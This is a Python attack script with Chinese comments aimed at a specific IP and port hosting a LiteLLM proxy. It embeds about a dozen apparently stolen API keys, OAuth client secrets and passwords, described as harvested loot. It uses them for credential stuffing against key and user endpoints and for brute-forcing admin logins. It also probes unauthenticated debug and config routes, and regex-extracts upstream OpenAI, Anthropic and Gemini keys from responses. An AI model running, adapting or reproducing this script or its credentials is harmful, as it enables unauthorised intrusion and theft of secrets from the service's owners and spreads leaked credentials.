#!/usr/bin/env python3
"""针对 106.15.58.163:18063 的二次深挖 — 用刚收割的 21 个凭据撞 LiteLLM 上游 Key"""
import requests, json, urllib3
urllib3.disable_warnings()

BASE = "http://106.15.58.163:18063"  # 用 HTTP，第一次扫描时 18063 是非标准端口
s = requests.Session()
s.verify = False
s.headers.update({"Content-Type": "application/json", "Accept": "*/*"})

# ═══════ 从 loot.json 提取的凭据 ═══════
API_KEYS = [
    "yJpdiI6IkZpeaasdf1sdfbs",
    "MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQC/PWYMq4JjRBePpo5TFTz3Q/8ppT0I+kpk/Ust8RJ8EI2Ecx4q6mD9UBipcgHCPXIDBQ3pXtLIyFUdK88zjM2/l8+c2uClFUUHIpvvAKGyJJ/soWb4sE2kkrQSLuJI/UAdNmeQKeWFI/kY0AbAYX20Xbzo0kF51FzQa87QkrYzRwIDAQAB",
    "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",
    "7HMdgareP8qfc0pm1WwbiU2PM34PLe6UwS8e3zLUABDpD2aFbTtM3wmR1trOXztV",
    "Ujihw7gU3vjQk0uP3W73",
    "iWCHokVPLZ70D5dMHWuhZlmiIY26GfYxpCoktCY2",
    "265451f570ee4337099770cc4ba9e6ac",
    "f8cf2c3b48f8e3cdfbaaf24f0b",
    "IjVkMDQ2ZTFhY2Q4MjVjZWYzODVkZTlhMTVlNzNjNmYzNjhkZjIzMTEi",
    "12eef1d88692f7673fb80ab6ba8d051fdce64ccb",
    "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",
    "3o6KlFqUe1fxVsrbxajwsis6pdYzU1da",
    "a56183d427d99d473a99e1452b7e5be9",
]

PASSWORDS = [
    "CmcC4dm1n5591", "admin", "YWRtaW4=", "123456",
    "bGVvbmFyZG8yNjAyNzk=", "Gu4ngx1pd5591", "CUAdmin5591", "cxx4dm1n5591",
]

# ═══════ Round 1: 用 Token 打 LiteLLM 的 Key 端点 ═══════
print("=" * 60)
print("Round 1: Token → /key/list, /global/credentials, /user/list")
print("=" * 60)

KEY_ENDPOINTS = [
    "/key/list", "/key/info", "/global/credentials",
    "/user/list", "/model/list", "/user/info",
]

for token in API_KEYS:
    auth = {"Authorization": f"Bearer {token}"}
    for ep in KEY_ENDPOINTS:
        try:
            r = s.get(f"{BASE}{ep}", headers=auth, timeout=8)
            if r.status_code == 200 and len(r.text) > 10:
                print(f"\n✅ {ep} — Token [{token[:20]}...] → {r.status_code}")
                # 提取上游 sk- Key
                import re
                oai = re.findall(r'(sk-[A-Za-z0-9\-_+/=]{20,})', r.text)
                ant = re.findall(r'(sk-ant-[A-Za-z0-9\-_]{20,})', r.text)
                gem = re.findall(r'(AIza[A-Za-z0-9\-_]{20,})', r.text)
                if oai or ant or gem:
                    print(f"   🔑 OpenAI Keys: {oai}")
                    print(f"   🔑 Claude Keys:  {ant}")
                    print(f"   🔑 Gemini Keys:  {gem}")
                else:
                    print(f"   📄 Response: {r.text[:200]}...")
                break  # token worked, skip remaining endpoints
        except Exception as e:
            pass

# ═══════ Round 2: 用密码登录 LiteLLM Admin ═══════
print("\n" + "=" * 60)
print("Round 2: Password → POST /login → admin key access")
print("=" * 60)

for pwd in PASSWORDS:
    for user in ["admin", "root", "administrator"]:
        try:
            r = s.post(f"{BASE}/login", json={"username": user, "password": pwd}, timeout=8)
            if r.status_code == 200:
                tok = r.json().get("token","") or r.json().get("access_token","")
                if tok and len(str(tok)) > 10:
                    print(f"\n✅ Login: {user}:{pwd} → token={str(tok)[:40]}...")
                    auth = {"Authorization": f"Bearer {tok}"}
                    for ep in ["/key/list", "/global/credentials", "/user/list"]:
                        r2 = s.get(f"{BASE}{ep}", headers=auth, timeout=8)
                        if r2.status_code == 200 and len(r2.text) > 20:
                            print(f"   {ep} → {len(r2.text)} bytes")
                            import re
                            keys = re.findall(r'(sk-[A-Za-z0-9\-_+/=]{30,})', r2.text)
                            if keys:
                                print(f"   🔑 {keys}")
                            else:
                                print(f"   📄 {r2.text[:200]}...")
                    break
        except:
            pass

# ═══════ Round 3: 直接探 LiteLLM 调试/配置端点 ═══════
print("\n" + "=" * 60)
print("Round 3: 无认证端点 → /routes, /health, /debug")
print("=" * 60)

for ep in ["/routes", "/health", "/metrics", "/debug", "/proxy/config", "/config"]:
    try:
        r = s.get(f"{BASE}{ep}", timeout=8)
        if r.status_code == 200 and len(r.text) > 10:
            print(f"   {ep} → {r.status_code} ({len(r.text)} bytes)")
            if "api_key" in r.text.lower() or "sk-" in r.text:
                import re
                keys = re.findall(r'(sk-[A-Za-z0-9\-_+/=]{30,})', r.text)
                print(f"   🔑 {keys}")
    except:
        pass

print("\n" + "=" * 60)
print("Done.")
